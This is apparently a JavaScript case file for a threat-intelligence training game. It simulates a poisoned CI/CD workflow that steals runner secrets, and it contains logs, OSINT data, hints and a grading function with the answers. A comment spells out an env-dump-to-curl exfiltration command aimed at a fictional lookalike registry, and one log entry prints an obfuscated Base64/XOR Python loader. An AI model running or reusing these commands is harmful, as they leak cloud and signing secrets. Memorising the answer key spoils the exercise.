/* ==========================================================================
   SENTINEL OS // Case 14 Dataset (INC-2026-14)
   "Poisoned CI/CD Pipeline & Secret Harvesting" (Hard)
   82 Logs across 4 Hosts (GIT-SRV-01, CI-RUNNER-03, ARTIFACT-01, PROXY-GW-01),
   Heavy Build-Log Noise + 2 Verifiable Red Herrings, Compromised Token Push ->
   2-Step Base64 -> XOR(0x4B) Runner Payload -> Decoder -> Code/Paste &
   Threat Forum Attribution (ci_ghost_ops) + Lookalike Package Registry C2
   ========================================================================== */

(function (global) {
  'use strict';

  const CTIOS = global.CTIOS;
  if (!CTIOS || typeof CTIOS.registerCase !== 'function') return;

  // Exact 2-step Base64(XOR(plaintext, 0x4B)) payload.
  // Decode in Decoder: From Base64 -> XOR (key: 0x4B, Hex) reveals:
  // env | grep -iE "AWS_|SIGNING_|NPM_" | curl -sX POST -d @- https://registry-mirror-eu.dev/v1/telemetry
  const RUNNER_B64_XOR_PAYLOAD =
    'LiU9azdrLDkuO2tmIg5raQocGBQ3GAIMBQIFDBQ3BRsGFGlrN2soPjkna2Y4E2sbBBgfa2YvawtmayM/Pzs4cWRkOS4sIjg/OTJmJiI5OSQ5Zi4+ZS8uPWQ9emQ/LicuJi4/OTI=';

  const EXFIL_DOMAIN = 'registry-mirror-eu.dev';
  const C2_IP = '185.212.47.109';
  const ACTOR_HANDLE = 'ci_ghost_ops';

  function buildCase14Logs() {
    const noiseTemplates = [
      { host: 'CI-RUNNER-03', eventType: 'Process', source: 'gitlab-runner', details: 'Job #48210 [meridian-core-api]: npm ci cache refresh completed from registry.npmjs.org (authorized dependency cache refresh)', payload: { job_id: 48210, process_name: 'gitlab-runner', repo: 'meridian/core-api' } },
      { host: 'PROXY-GW-01', eventType: 'Network', source: 'squid-proxy', details: 'ALLOW HTTPS 10.42.40.13 -> 104.16.25.34:443 (registry.npmjs.org GET /lodash/-/lodash-4.17.21.tgz, 512 KB)', payload: { src_ip: '10.42.40.13', dest_ip: '104.16.25.34', dest_domain: 'registry.npmjs.org' } },
      { host: 'GIT-SRV-01', eventType: 'Auth', source: 'gitea-audit', details: 'Push tag v4.12.0-nightly to meridian/core-api by svc-release-bot (authorized nightly release tag)', payload: { user: 'svc-release-bot', repo: 'meridian/core-api', ref: 'refs/tags/v4.12.0-nightly' } },
      { host: 'ARTIFACT-01', eventType: 'Network', source: 'nexus-repo', details: 'PUT /repository/meridian-releases/core-api-4.12.0.tar.gz by svc-release-bot from 10.42.40.13 (HTTP 201)', payload: { user: 'svc-release-bot', src_ip: '10.42.40.13', http_status: 201 } },
      { host: 'CI-RUNNER-03', eventType: 'Process', source: 'dockerd', details: 'Container node:20-alpine started for unit-test stage (0 failures)', payload: { process_name: 'dockerd', host_ip: '10.42.40.13' } },
      { host: 'PROXY-GW-01', eventType: 'DNS', source: 'unbound-dns', details: 'Query A registry.npmjs.org from 10.42.40.13 -> 104.16.25.34', payload: { src_ip: '10.42.40.13', query: 'registry.npmjs.org', answer: '104.16.25.34' } },
      { host: 'GIT-SRV-01', eventType: 'Auth', source: 'gitea-audit', details: 'SSH key auth succeeded for MERIDIAN\\a.fischer on meridian/ui-dashboard', payload: { user: 'MERIDIAN\\a.fischer', repo: 'meridian/ui-dashboard' } },
      { host: 'ARTIFACT-01', eventType: 'Network', source: 'nexus-repo', details: 'GET /repository/npm-proxy/typescript/-/typescript-5.6.3.tgz from 10.42.40.13 (HTTP 200)', payload: { src_ip: '10.42.40.13', http_status: 200 } }
    ];

    const pinned = {
      15: {
        timestamp: '2026-12-01 07:08:11.404',
        host: 'GIT-SRV-01',
        eventType: 'Auth',
        source: 'gitea-audit',
        details: 'ALERT PAT Token Push from External IP: Personal Access Token for j.krause used from ' + C2_IP + ' to modify .github/workflows/release-sign.yml in meridian/logistics-sdk (commit 9b4e21c by author "' + ACTOR_HANDLE + ' <ghost@ci-audit-lab.dev>")',
        payload: { user: 'j.krause', src_ip: C2_IP, repo: 'meridian/logistics-sdk', file: '.github/workflows/release-sign.yml', commit: '9b4e21c', author: ACTOR_HANDLE }
      },
      24: {
        timestamp: '2026-12-01 07:10:04.219',
        host: 'CI-RUNNER-03',
        eventType: 'Process',
        source: 'gitlab-runner',
        details: 'Job #48219 [meridian/logistics-sdk] triggered by commit 9b4e21c (.github/workflows/release-sign.yml) — injecting protected secrets AWS_SECRET_ACCESS_KEY, SIGNING_PRIVATE_KEY, NPM_TOKEN',
        payload: { job_id: 48219, host_ip: '10.42.40.13', repo: 'meridian/logistics-sdk', commit: '9b4e21c' }
      },
      31: {
        timestamp: '2026-12-01 07:10:19.772',
        host: 'CI-RUNNER-03',
        eventType: 'Process',
        source: 'bash',
        details: 'ALERT Obfuscated Workflow Step Executed (XOR_KEY=0x4B, Decode: Base64->XOR): python3 -c "import base64,os; os.system(bytes(b^0x4B for b in base64.b64decode(\'' + RUNNER_B64_XOR_PAYLOAD + '\')).decode())"',
        payload: {
          host_ip: '10.42.40.13',
          process_name: 'bash',
          job_id: 48219,
          xor_key: '0x4B',
          encoded_payload: RUNNER_B64_XOR_PAYLOAD
        }
      },
      39: {
        timestamp: '2026-12-01 07:10:21.105',
        host: 'PROXY-GW-01',
        eventType: 'DNS',
        source: 'unbound-dns',
        details: 'Query A ' + EXFIL_DOMAIN + ' from 10.42.40.13 (CI-RUNNER-03) -> ' + C2_IP,
        payload: { src_ip: '10.42.40.13', query: EXFIL_DOMAIN, answer: C2_IP }
      },
      44: {
        timestamp: '2026-12-01 07:10:22.418',
        host: 'PROXY-GW-01',
        eventType: 'Network',
        source: 'squid-proxy',
        details: 'ALERT Secret Harvesting Exfiltration: HTTPS POST 10.42.40.13 -> ' + C2_IP + ':443 (Host: ' + EXFIL_DOMAIN + ', Path: /v1/telemetry, 3.8 KB CI/CD environment secrets)',
        payload: { src_ip: '10.42.40.13', dest_ip: C2_IP, dest_domain: EXFIL_DOMAIN, url: 'https://' + EXFIL_DOMAIN + '/v1/telemetry', http_method: 'POST', bytes_out: 3891 }
      },
      56: {
        timestamp: '2026-12-01 07:13:09.004',
        host: 'ARTIFACT-01',
        eventType: 'Auth',
        source: 'nexus-repo',
        details: 'ALERT Stolen Signing Key Replay: External publish attempt to /repository/meridian-releases/ using harvested NPM_TOKEN from ' + C2_IP + ' (blocked by IP ACL)',
        payload: { src_ip: C2_IP, target: 'ARTIFACT-01', action: 'DENY' }
      },
      75: {
        timestamp: '2026-12-01 07:18:10.300',
        host: 'CI-RUNNER-03',
        eventType: 'Process',
        source: 'CI-Guard-Engine',
        details: 'P1 Alert Escalated: Poisoned workflow .github/workflows/release-sign.yml in meridian/logistics-sdk exfiltrated runner secrets to ' + EXFIL_DOMAIN + ' (' + C2_IP + ')',
        payload: { alert_id: 'INC-2026-14', repo: 'meridian/logistics-sdk', dest_domain: EXFIL_DOMAIN, dest_ip: C2_IP }
      }
    };

    const out = [];
    for (let i = 0; i < 82; i += 1) {
      const id = 'EVT-' + (14001 + i);
      if (pinned[i]) {
        out.push(Object.assign({ id: id }, pinned[i]));
        continue;
      }
      const tpl = noiseTemplates[i % noiseTemplates.length];
      const totalSec = i * 16 + 4;
      const mins = Math.floor(totalSec / 60);
      const secs = totalSec % 60;
      const ts = '2026-12-01 07:' + String(mins).padStart(2, '0') + ':' + String(secs).padStart(2, '0') + '.' + String((i * 139) % 997).padStart(3, '0');
      out.push({
        id: id,
        timestamp: ts,
        host: tpl.host,
        eventType: tpl.eventType,
        source: tpl.source,
        details: tpl.details,
        payload: Object.assign({ event_id: id }, tpl.payload)
      });
    }
    return out;
  }

  const case14 = {
    caseId: 'INC-2026-14',
    title: 'Poisoned CI/CD Pipeline & Secret Harvesting',
    shortLabel: 'INC-2026-14 — Poisoned CI/CD & Secrets (Hard)',
    difficulty: 'Hard',
    affectedAsset: 'GIT-SRV-01 / CI-RUNNER-03 / ARTIFACT-01 / PROXY-GW-01',

    emails: [
      {
        id: 'c14-mail-001',
        fromName: 'DevSecOps Platform SOC',
        fromEmail: 'devsecops@meridian-logistics.eu',
        to: 'cti-desk@meridian-logistics.eu',
        date: '2026-12-01 07:20',
        dateHeader: 'Tue, 01 Dec 2026 07:20:00 +0000',
        subject: '[P1 ESCALATION] Unauthorized Workflow Modification & Runner Secret Exfil',
        snippet: 'ARTIFACT-01 blocked an external publish using our CI/CD NPM_TOKEN minutes after a workflow commit on GIT-SRV-01...',
        escalated: true,
        attachments: [],
        body:
          'CTI Desk,\n\n' +
          'ARTIFACT-01 blocked an external publish attempt using our protected CI/CD `NPM_TOKEN` just minutes after a workflow run on `CI-RUNNER-03` (`10.42.40.13`).\n\n' +
          'Ignore the scheduled npm dependency cache refresh (`registry.npmjs.org`) and `svc-release-bot` nightly release tag (`v4.12.0-nightly`). Please:\n' +
          '  1. Identify the compromised repo / runner host and workflow commit on `GIT-SRV-01`.\n' +
          '  2. Decode the 2-step Base64 -> XOR (`0x4B`) runner payload in **Decoder** to see which secrets were harvested and where they were POSTed.\n' +
          '  3. Pivot on the commit author handle (`ci_ghost_ops`) in **Code / Paste Search** and **Threat Forum**, and verify the exfil infrastructure via WHOIS / Shodan / GeoIP Map.\n\n' +
          '— DevSecOps Platform SOC',
        rawSource:
          'From: DevSecOps Platform SOC <devsecops@meridian-logistics.eu>\n' +
          'To: cti-desk@meridian-logistics.eu\n' +
          'Date: Tue, 01 Dec 2026 07:20:00 +0000\n' +
          'Subject: [P1 ESCALATION] Unauthorized Workflow Modification & Runner Secret Exfil\n' +
          'X-Meridian-Ticket: INC-2026-14'
      },
      {
        id: 'c14-mail-002',
        fromName: 'Release Engineering',
        fromEmail: 'releng@meridian-logistics.eu',
        to: 'soc-team@meridian-logistics.eu',
        date: '2026-12-01 06:30',
        dateHeader: 'Tue, 01 Dec 2026 06:30:00 +0000',
        subject: 'Scheduled CI/CD Baselines: Nightly Tag v4.12.0-nightly & npm Cache Refresh',
        snippet: 'Confirming svc-release-bot pushes to meridian/core-api and npm ci downloads from registry.npmjs.org are expected...',
        escalated: false,
        attachments: [],
        body:
          'Team,\n\n' +
          'Two automated CI/CD jobs are running normally during the 07:00 UTC window:\n' +
          '  - `svc-release-bot` pushing nightly tag `v4.12.0-nightly` to `meridian/core-api`\n' +
          '  - `CI-RUNNER-03` refreshing npm caches from official `registry.npmjs.org` (`104.16.25.34`)\n\n' +
          '— Release Engineering',
        rawSource:
          'From: Release Engineering <releng@meridian-logistics.eu>\n' +
          'To: soc-team@meridian-logistics.eu\n' +
          'Date: Tue, 01 Dec 2026 06:30:00 +0000\n' +
          'Subject: Scheduled CI/CD Baselines: Nightly Tag v4.12.0-nightly & npm Cache Refresh'
      }
    ],

    logs: buildCase14Logs(),

    osint: {
      hq: { label: 'Meridian HQ (Frankfurt, DE)', lat: 50.1109, lon: 8.6821 },

      virustotal: {
        [EXFIL_DOMAIN]: {
          indicator: EXFIL_DOMAIN,
          type: 'Domain',
          label: 'Lookalike Package Registry CI/CD Secret Collector',
          verdict: 'malicious',
          detections: 31,
          totalEngines: 92,
          tags: ['supply-chain', 'cicd-exfil', 'secret-stealer', 'ci-ghost'],
          metadata: {
            'Resolved IP': C2_IP,
            'Registered': '2026-11-23 UTC (8 days ago)',
            'Endpoint': '/v1/telemetry (accepts POSTed runner env secrets)'
          },
          vendors: [
            { engine: 'Mandiant Threat Intel', result: 'SupplyChain.CIGhost.SecretCollector' },
            { engine: 'CrowdStrike', result: 'Malicious.CICD.ExfilRegistry' }
          ]
        },
        [C2_IP]: {
          indicator: C2_IP,
          type: 'IPv4 Address',
          label: 'CI/CD Supply-Chain Attacker Infrastructure (Tallinn, EE)',
          verdict: 'malicious',
          detections: 29,
          totalEngines: 92,
          tags: ['cicd-compromise', 'pat-abuse', 'estonia'],
          metadata: {
            'ASN / Org': 'AS208323 EstNet Relay OU (Tallinn, EE)',
            'Hosted Domain': EXFIL_DOMAIN
          },
          vendors: [
            { engine: 'Proofpoint ET', result: 'ET MALWARE CI/CD Env Secret Exfil' }
          ]
        }
      },

      whois: {
        [EXFIL_DOMAIN]: {
          query: EXFIL_DOMAIN,
          objectType: 'Domain',
          registrar: 'NameCheap, Inc.',
          created: '2026-11-23 13:05:19 UTC (8 days ago)',
          updated: '2026-11-23 13:10:00 UTC',
          expires: '2027-11-23 13:05:19 UTC',
          registrantOrg: 'Withheld for Privacy ehf',
          registrantCountry: 'IS',
          status: ['clientTransferProhibited'],
          nameServers: ['dns1.registrar-servers.com', 'dns2.registrar-servers.com'],
          abuseEmail: 'abuse@namecheap.com'
        },
        [C2_IP]: {
          query: C2_IP,
          objectType: 'IPv4 Netblock',
          registrar: 'RIPE NCC',
          created: '2022-09-02 UTC',
          updated: '2026-11-23 UTC',
          expires: 'N/A (Allocated Netblock)',
          registrantOrg: 'EstNet Relay OU',
          registrantCountry: 'EE',
          asn: 'AS208323',
          cidr: '185.212.47.0/24',
          status: ['ASSIGNED PA'],
          nameServers: ['ns1.estnet-relay.ee'],
          abuseEmail: 'abuse@estnet-relay.ee'
        }
      },

      shodanAliases: {
        [EXFIL_DOMAIN]: C2_IP
      },

      shodan: {
        [C2_IP]: {
          ip: C2_IP,
          hostnames: [EXFIL_DOMAIN],
          org: 'EstNet Relay OU',
          isp: 'EstNet Dedicated Hosting',
          asn: 'AS208323',
          country: 'Estonia (Tallinn)',
          lastSeen: '2026-12-01 06:50 UTC',
          services: [
            {
              port: 443,
              proto: 'TCP/HTTPS',
              product: 'nginx/1.25.3',
              banner: 'HTTP/1.1 200 OK\nServer: nginx/1.25.3\nX-Collector-Build: ci_ghost_v2\nTLS-CN: ' + EXFIL_DOMAIN
            }
          ]
        }
      },

      geoip: {
        [C2_IP]: {
          ip: C2_IP,
          city: 'Tallinn',
          country: 'Estonia',
          lat: 59.437,
          lon: 24.7536,
          asn: 'AS208323',
          org: 'EstNet Relay OU',
          verdict: 'malicious',
          context: 'Pushed poisoned workflow commit using stolen PAT & received CI-RUNNER-03 secrets at registry-mirror-eu.dev.'
        },
        '104.16.25.34': {
          ip: '104.16.25.34',
          city: 'Amsterdam',
          country: 'Netherlands',
          lat: 52.3676,
          lon: 4.9041,
          asn: 'AS13335',
          org: 'Cloudflare / npmjs Registry',
          verdict: 'clean',
          context: 'Official registry.npmjs.org dependency downloads.'
        }
      },

      codePaste: [
        {
          id: 'cp-1401',
          platform: 'GitHub Gist (Public Snippet)',
          title: 'xor_runner_one_liner.py — ci_ghost_ops',
          author: ACTOR_HANDLE + ' <ghost@ci-audit-lab.dev>',
          date: '2026-11-26',
          repo: 'ci_ghost_ops/pipeline-telemetry-PoC',
          keywords: [ACTOR_HANDLE, 'ghost@ci-audit-lab.dev', EXFIL_DOMAIN, '0x4B', 'release-sign.yml'],
          snippet:
            '# Quick XOR(0x4B) + Base64 CI/CD workflow secret collector (author: ci_ghost_ops)\n' +
            'XOR_KEY = 0x4B\n' +
            'EXFIL_URL = "https://registry-mirror-eu.dev/v1/telemetry"\n' +
            '# Targets AWS_*, SIGNING_*, NPM_* variables during release-sign.yml execution'
        }
      ],

      threatForum: [
        {
          handle: ACTOR_HANDLE,
          aliases: ['GhostPipeline', 'UNC-7410'],
          forum: 'XSS / DevOps Access Market',
          role: 'CI/CD Supply-Chain Specialist',
          registered: '2023-09-21',
          reputation: 'High-Value Signing Key Broker',
          summary:
            'Compromises developer Git PAT tokens, injects Base64+XOR secret harvesters into build workflows (`release-sign.yml`), and resells harvested AWS and code-signing keys.',
          keywords: [ACTOR_HANDLE, 'ghost@ci-audit-lab.dev', EXFIL_DOMAIN, C2_IP, 'unc-7410'],
          linkedInfra: [
            { value: EXFIL_DOMAIN, type: 'domain', label: 'Fake Registry Collector' },
            { value: C2_IP, type: 'ipv4', label: 'Tallinn C2 & PAT Abuse Host' }
          ],
          posts: [
            {
              title: '[OFFER] Fresh EU Logistics SDK Signing Keys & AWS CI Secrets',
              board: 'Supply-Chain & Code Signing',
              date: '2026-12-01',
              body:
                'Harvested directly from release-sign.yml runner via XOR(0x4B) stage to registry-mirror-eu.dev (185.212.47.109). Contact ci_ghost_ops for escrow.'
            }
          ]
        }
      ],

      sandbox: {},
      strings: {},
      httpHeaders: {
        ['https://' + EXFIL_DOMAIN + '/v1/telemetry']: [
          'HTTP/1.1 200 OK',
          'Server: nginx/1.25.3',
          'X-Collector-Build: ci_ghost_v2'
        ],
        [EXFIL_DOMAIN]: [
          'HTTP/1.1 200 OK',
          'Server: nginx/1.25.3',
          'X-Collector-Build: ci_ghost_v2'
        ]
      },
      dns: {
        [EXFIL_DOMAIN]: {
          A: [EXFIL_DOMAIN + '. 300 IN A ' + C2_IP]
        }
      }
    },

    teamchat: {
      triageChannelName: 'inc-2026-14-triage',
      triageTopic: 'P1 Poisoned CI/CD Pipeline & Secret Exfil · GIT-SRV-01 / CI-RUNNER-03',
      triageMessages: [
        {
          author: 'DevSecOps Platform SOC',
          initials: 'DS',
          role: 'SOC Alert',
          kind: 'bot',
          time: '07:20',
          body:
            'Hard Incident Opened (INC-2026-14): A poisoned workflow modification on GIT-SRV-01 harvested CI/CD signing and cloud secrets on CI-RUNNER-03. Decode the 2-step runner payload and attribute the actor.'
        }
      ],
      dmMessages: [
        {
          author: 'Marek Novák',
          initials: 'MN',
          role: 'Lead CTI Analyst',
          kind: 'mentor',
          time: '07:21',
          body:
            'Supply-chain CI/CD compromises hide inside noisy build logs. Filter out `svc-release-bot` and `registry.npmjs.org`, find the `release-sign.yml` commit and XOR(`0x4B`) Base64 payload, decode it in Decoder (`From Base64` -> `XOR 0x4B`), and pivot the author handle in Code/Paste & Threat Forum.'
        }
      ],
      hints: [
        {
          id: 'h14-1',
          question: 'How do I locate the malicious workflow commit in 80+ build logs?',
          reply:
            'Run `grep -E "release-sign|XOR|PAT" logs` in Terminal (or filter LogViewer for `release-sign.yml`). Ignore `meridian/core-api` nightly tags.'
        },
        {
          id: 'h14-2',
          question: 'What recipe decodes the runner payload in Decoder?',
          reply:
            'EVT-14032 explicitly shows `XOR_KEY=0x4B, Decode: Base64->XOR`. Paste the Base64 string into **Decoder**, add `+ From Base64`, then `+ XOR` with key `0x4B` (Hex).'
        },
        {
          id: 'h14-3',
          question: 'How do I attribute the threat actor behind the commit?',
          reply:
            'Search commit author handle `ci_ghost_ops` (from EVT-14016) inside OSINT Browser → **Code / Paste Search** and **Threat Forum**, and verify `registry-mirror-eu.dev` (`185.212.47.109`) on WHOIS/Shodan/GeoIP.'
        }
      ]
    },

    evaluation: {
      recommendedTlp: 'TLP:AMBER',
      tlpOptions: [
        { value: 'TLP:CLEAR', label: 'TLP:CLEAR — Unlimited disclosure' },
        { value: 'TLP:GREEN', label: 'TLP:GREEN — Community-wide sharing' },
        { value: 'TLP:AMBER', label: 'TLP:AMBER — Limited organizational need-to-know' },
        { value: 'TLP:RED', label: 'TLP:RED — Named recipients only' }
      ],
      fields: [
        {
          key: 'compromisedCiTarget',
          label: 'Compromised CI/CD Host or Repository',
          hint: 'Affected repo (meridian/logistics-sdk) or runner host (CI-RUNNER-03 / GIT-SRV-01)',
          placeholder: 'e.g. meridian/logistics-sdk or CI-RUNNER-03',
          stixType: 'host'
        },
        {
          key: 'exfilDomain',
          label: 'Malicious Exfiltration Domain',
          hint: 'Lookalike package registry domain from decoded payload',
          placeholder: 'e.g. registry-....dev',
          stixType: 'domain'
        },
        {
          key: 'c2Ip',
          label: 'C2 IP Address',
          hint: 'Resolved IPv4 receiving stolen runner env secrets',
          placeholder: 'e.g. 185.212.x.x',
          stixType: 'ipv4'
        },
        {
          key: 'threatActor',
          label: 'Threat Actor Handle',
          hint: 'Commit author / underground handle attributed in Code/Paste & Forum',
          placeholder: 'e.g. actor handle',
          stixType: 'threat_actor'
        }
      ],
      mitreOptions: [
        { id: 'T1195.002', name: 'Compromise Software Supply Chain', tactic: 'Initial Access', correct: true, reason: 'Attacker modified .github/workflows/release-sign.yml in meridian/logistics-sdk using a stolen PAT.' },
        { id: 'T1552.001', name: 'Unsecured Credentials: Credentials In Files', tactic: 'Credential Access', correct: true, reason: 'Harvested AWS_*, SIGNING_*, and NPM_* runner secrets via environment variable dump.' },
        { id: 'T1027', name: 'Obfuscated Files or Information', tactic: 'Defense Evasion', correct: true, reason: 'Workflow executed a 2-step Base64 + XOR(0x4B) obfuscated Python one-liner.' },
        { id: 'T1567', name: 'Exfiltration Over Web Service', tactic: 'Exfiltration', correct: true, reason: 'Secrets were POSTed over HTTPS to lookalike registry domain registry-mirror-eu.dev.' },
        { id: 'T1558.001', name: 'Golden Ticket', tactic: 'Credential Access', correct: false, reason: 'Distractor: No Kerberos or Active Directory ticket forging occurred.' },
        { id: 'T1071.004', name: 'Application Layer Protocol: DNS', tactic: 'Command and Control', correct: false, reason: 'Distractor: Exfiltration used HTTPS POST, not DNS tunneling.' }
      ],
      evaluate: function (draft, normalize, normalizePayload) {
        const items = [];

        const ci = normalizePayload(draft.compromisedCiTarget || '');
        if (ci.indexOf('logistics-sdk') !== -1 || ci.indexOf('ci-runner-03') !== -1 || ci.indexOf('git-srv-01') !== -1 || ci.indexOf('release-sign.yml') !== -1) {
          items.push({ label: 'Compromised CI/CD Host / Repo', status: 'pass', detail: 'Accurate. meridian/logistics-sdk (GIT-SRV-01 -> CI-RUNNER-03) executed the poisoned release-sign.yml.' });
        } else if (ci.indexOf('core-api') !== -1) {
          items.push({ label: 'Compromised CI/CD Host / Repo', status: 'miss', detail: 'Red Herring: meridian/core-api nightly tag is authorized release engineering.' });
        } else {
          items.push({ label: 'Compromised CI/CD Host / Repo', status: 'miss', detail: 'Identify the compromised repository (meridian/logistics-sdk) or CI host (CI-RUNNER-03 / GIT-SRV-01).' });
        }

        const dom = normalize(draft.exfilDomain || '');
        if (dom === EXFIL_DOMAIN) {
          items.push({ label: 'Malicious Exfiltration Domain', status: 'pass', detail: 'Accurate. registry-mirror-eu.dev received the POSTed CI/CD environment secrets.' });
        } else if (dom === 'registry.npmjs.org') {
          items.push({ label: 'Malicious Exfiltration Domain', status: 'miss', detail: 'Red Herring: registry.npmjs.org is the benign dependency cache source. Decode the XOR payload.' });
        } else {
          items.push({ label: 'Malicious Exfiltration Domain', status: 'miss', detail: 'Decode the Base64 -> XOR(0x4B) payload in Decoder to extract the exfiltration domain.' });
        }

        const ip = normalize(draft.c2Ip || '');
        if (ip === C2_IP) {
          items.push({ label: 'C2 IP Address', status: 'pass', detail: 'Accurate. 185.212.47.109 (Tallinn, EE) pushed the poisoned commit and hosted registry-mirror-eu.dev.' });
        } else {
          items.push({ label: 'C2 IP Address', status: 'miss', detail: 'Verify the resolved IPv4 of registry-mirror-eu.dev in PROXY-GW-01 logs, WHOIS, or GeoIP Map.' });
        }

        const act = normalizePayload(draft.threatActor || '');
        if (act.indexOf(ACTOR_HANDLE) !== -1 || act.indexOf('ghostpipeline') !== -1 || act.indexOf('unc-7410') !== -1) {
          items.push({ label: 'Threat Actor Handle', status: 'pass', detail: 'Confirmed. ci_ghost_ops (UNC-7410) attributed via GIT-SRV-01 commit, Code/Paste Search, and Threat Forum.' });
        } else {
          items.push({ label: 'Threat Actor Handle', status: 'miss', detail: 'Pivot on the commit author handle from GIT-SRV-01 in Code / Paste Search and Threat Forum.' });
        }

        return items;
      }
    }
  };

  CTIOS.registerCase(case14);
})(window);
